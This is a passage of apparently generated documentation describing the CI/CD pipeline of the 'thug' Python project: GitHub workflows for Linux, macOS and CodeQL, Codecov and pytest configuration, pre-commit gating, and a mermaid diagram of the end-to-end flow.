- Several system `.dylib` symlinks must be created before tox runs because weasyprint's dynamic linker lookups use different names on macOS [.github/workflows/osx.yml:49-54]().
- `ssdeep` requires `BUILD_LIB=1` and `--use-pep517` [.github/workflows/osx.yml:30]().

Sources: [.github/workflows/osx.yml:1-55]()

---

### CodeQL Workflow

[.github/workflows/codeql.yml:1-72]()

Runs static security analysis against `python` and `javascript` language targets.

| Property | Value |
|----------|-------|
| Trigger (push) | `master` branch only |
| Trigger (PR) | PRs targeting `master` |
| Trigger (schedule) | Weekly, Wednesdays at 00:00 UTC (`0 0 * * 3`) |
| Runner | `ubuntu-latest` |
| Languages analyzed | `python`, `javascript` |
| `fail-fast` | `false` |

The workflow uses `github/codeql-action/init@v2`, `github/codeql-action/autobuild@v2`, and `github/codeql-action/analyze@v2`. For pull request events, it checks out `HEAD^2` (the PR head) rather than the merge commit [.github/workflows/codeql.yml:41-43]().

Sources: [.github/workflows/codeql.yml:1-72]()

---

## Codecov Coverage Reporting

Coverage reporting is configured in [.codecov.yml:1-7]().

```
comment: off
ignore:
  - "thug/thug.py"
  - "thug/ActiveX/modules/XMLDOMParseError.py"
  - "thug/Analysis/awis/AWIS.py"
```

- PR comments from Codecov are disabled (`comment: off`).
- Three files are excluded from coverage measurement: the CLI entry point, a stub ActiveX error module, and the AWIS module.

Coverage data is produced by `pytest --cov-report xml` (run inside tox) and uploaded from the Linux workflow only via `codecov/codecov-action@v4` with the `CODECOV_TOKEN` repository secret [.github/workflows/linux.yml:71-75]().

The `[tool.coverage.run]` section in `pyproject.toml` adds an additional omit rule for `thug/Plugins/IPlugin.py` [pyproject.toml:178-181]().

Sources: [.codecov.yml:1-7](), [pyproject.toml:178-181](), [.github/workflows/linux.yml:71-75]()

---

## Pytest Configuration

pytest is configured in `pyproject.toml` under `[tool.pytest.ini_options]` [pyproject.toml:136-137]():

```
addopts = "--timeout 60 --exitfirst --cov=thug"
```

| Option | Effect |
|--------|--------|
| `--timeout 60` | Kill any test that runs longer than 60 seconds |
| `--exitfirst` | Stop the entire run on the first failure |
| `--cov=thug` | Measure coverage for the `thug` package |

Sources: [pyproject.toml:136-137]()

---

## Pre-commit Integration

`pre-commit run --all-files` is the final command executed in every tox environment [tox.ini:36](). This means linting and formatting checks gate the test run alongside pytest. The `pre-commit` package is included in the `test` extra [pyproject.toml:99]().

---

## Full Pipeline Overview

**Diagram: end-to-end CI/CD pipeline**

```mermaid
flowchart TD
    subgraph "Trigger"
        PUSH["git push / pull_request"]
        SCHED["Weekly cron (Wednesdays)"]
    end

    subgraph "linux.yml (ubuntu-22.04)"
        LA["apt-get: libfuzzy-dev graphviz tesseract unrar"]
        LB["Build libemu from source"]
        LC["pip: tox tox-gh-actions appdirs"]
        LD["cp thug/conf/* → /etc/thug/"]
        LE["sysctl tuning"]
        LF["ElasticSearch 8.11.0 service"]
        LG["MongoDB service"]
        LH["tox (py310-py314)"]
        LI["codecov/codecov-action@v4"]
        LA --> LB --> LC --> LD --> LE --> LF --> LG --> LH --> LI
    end

    subgraph "osx.yml (macos-14)"
        MA["brew: graphviz tesseract libmagic"]
        MB["Build libemu from source"]
        MC["pip: tox tox-gh-actions pygraphviz ssdeep"]
        MD["cp thug/conf/* → /etc/thug/"]
        ME["dylib symlinks for weasyprint"]
        MF["tox (py310-py314)"]
        MA --> MB --> MC --> MD --> ME --> MF
    end

    subgraph "codeql.yml (ubuntu-latest)"
        CA["CodeQL init: python + javascript"]
        CB["Autobuild"]
        CC["CodeQL analyze"]
        CA --> CB --> CC
    end

    subgraph "tox testenv"
        T1["pip install ."]
        T2["pip install .[test]"]
        T3["thug --version"]
        T4["pytest --cov-report xml"]
        T5["pre-commit run --all-files"]
        T1 --> T2 --> T3 --> T4 --> T5
    end

    PUSH --> linux.yml
    PUSH --> osx.yml
    PUSH --> codeql.yml
    SCHED --> codeql.yml

    LH --> tox_testenv["tox testenv"]
    MF --> tox_testenv2["tox testenv"]
```

Sources: [.github/workflows/linux.yml:1-76](), [.github/workflows/osx.yml:1-55](), [.github/workflows/codeql.yml:1-72](), [tox.ini:1-36](), [pyproject.toml:1-185]()